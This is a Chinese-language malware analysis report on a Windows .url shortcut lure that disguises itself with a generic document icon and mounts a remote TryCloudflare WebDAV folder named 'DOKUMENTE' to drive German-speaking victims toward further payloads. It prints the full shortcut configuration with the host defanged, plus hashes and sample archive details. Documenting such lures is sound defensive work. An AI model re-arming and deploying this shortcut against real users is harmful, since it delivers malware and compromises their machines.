# [sample] WinURL_WsgiDAV_2026Jul_TryCloudflareDokumenteIcon_d51f7074（2026-07-29 德语 `DOKUMENTE` WsgiDAV 云隧道 `.url`：通用文档图标伪装与远程目录挂载实样）

* **攻击类型**：其他用户行为诱骗 · 快捷方式通用文档图标伪装与云隧道 WebDAV 远程目录挂载诱导
* **活跃时间与地区**：2026-07-29 首次捕获（MalwareBazaar 入库） · 远程目录名使用德语 `DOKUMENTE`（“文档”），面向德语区 Windows 用户；原档案未披露具体感染规模与涉案金额
* **涉事软件与样本**：
  * **载体与文件名**：`d51f7074611b7384b6405179826b559f0b0682d6034750eae21f81085007e3ee`（Windows `InternetShortcut` 纯文本，体积 `207` 字节）
  * **恶意家族与图标伪装**：`WsgiDAV-TryCloudflare` · `IconFile=shell32[.]dll,1`（Windows 系统通用文件/文档图标，而非 PDF 图标）
  * **远程挂载目录（已去活）**：`file://junction-equation-kodak-counseling[.]trycloudflare[.]com@SSL/DavWWWRoot/DOKUMENTE`（远端目录内具体载荷未包含于当前单包归档内）
  * **SHA-256**：`d51f7074611b7384b6405179826b559f0b0682d6034750eae21f81085007e3ee`（加密归档 SHA-256：`b8a640f2bb93dfc6be8e1760a5b81030ea727461472bf54e6eb73a8ab152f27d`，体积 `454` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/WsgiDAV-TryCloudflare_d51f7074611b_d51f7074611b7384b6405179826b559f0b0682d6034750eae21f81085007e3ee.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/WsgiDAV-TryCloudflare_d51f7074611b7384.url`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：通用文档图标伪装快捷方式投递

* **行为序列与强迫交互**：
  1. 攻击者投递 207 字节纯文本 `.url` 网络快捷方式，在配置中显式指定 `IconFile=shell32[.]dll,1`，将其外观伪装为 Windows 通用文档/文件图标，掩盖远程网络指向属性。
  2. 文件内部不含任何可执行二进制、授权确认框或密码输入界面。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `.url` 实体仅包含快捷方式配置字段）。

#### 阶段 2：点击挂载 TryCloudflare `@SSL/DavWWWRoot` 远端目录

* **行为序列与强迫交互**：
  1. 受害者双击图标后，系统解析 `URL=file://junction-equation-kodak-counseling[.]trycloudflare[.]com@SSL/DavWWWRoot/DOKUMENTE`，借 WebClient 服务经 HTTPS 隧道挂载远端 WsgiDAV 暴露的 `DOKUMENTE`（德语“文档”）文件夹。
  2. 与直接指向单一 `.vbs`/`.exe` 的变体不同，该样本以目录作为目标，在资源管理器中呈现类似本地文件夹的浏览视图。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：目录视图诱导二次点击与静态边界

* **行为序列与强迫交互**：
  1. 远程目录在资源管理器打开后，按 WebDAV 目录投递机制诱导用户进一步双击其中放置的恶意脚本或可执行载荷。
  2. 静态边界：本地归档仅留存该 207 字节 `.url` 文件，远端 `DOKUMENTE` 目录内文件列表与下游载荷未落盘，后续交互属同类手法下的推断范围。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **`shell32.dll,1` 通用图标与远程目录挂载配置（已去活）**：
  * 全文为 207 字节明文 `[InternetShortcut]` 文本，采用标准 CLSID `{000214A0-0000-0000-C000-000000000046}` 与 `Prop3=19,9`（与同批 `8b35a9b2`、`9bfc5bc5` 一致），配合 `shell32[.]dll,1` 图标将 `URL` 指向 `@SSL/DavWWWRoot/DOKUMENTE` 目录：
```ini
[InternetShortcut]
URL=file://junction-equation-kodak-counseling[.]trycloudflare[.]com@SSL/DavWWWRoot/DOKUMENTE
IconFile=shell32[.]dll,1
IDList=
HotKey=0
[{000214A0-0000-0000-C000-000000000046}]
Prop3=19,9
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于原档案记录与本地落盘实样静态核验整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/d51f7074611b7384b6405179826b559f0b0682d6034750eae21f81085007e3ee/](https://bazaar.abuse.ch/sample/d51f7074611b7384b6405179826b559f0b0682d6034750eae21f81085007e3ee/)
  * **完整 SHA-256**：`d51f7074611b7384b6405179826b559f0b0682d6034750eae21f81085007e3ee`（加密归档 SHA-256：`b8a640f2bb93dfc6be8e1760a5b81030ea727461472bf54e6eb73a8ab152f27d`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/WsgiDAV-TryCloudflare_d51f7074611b_d51f7074611b7384b6405179826b559f0b0682d6034750eae21f81085007e3ee.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/WsgiDAV-TryCloudflare_d51f7074611b7384.url`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\d51f7074611b7384\d51f7074611b7384b6405179826b559f0b0682d6034750eae21f81085007e3ee.url`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\d51f7074611b7384\d51f7074611b7384b6405179826b559f0b0682d6034750eae21f81085007e3ee.zip`（归档密码 `infected`）
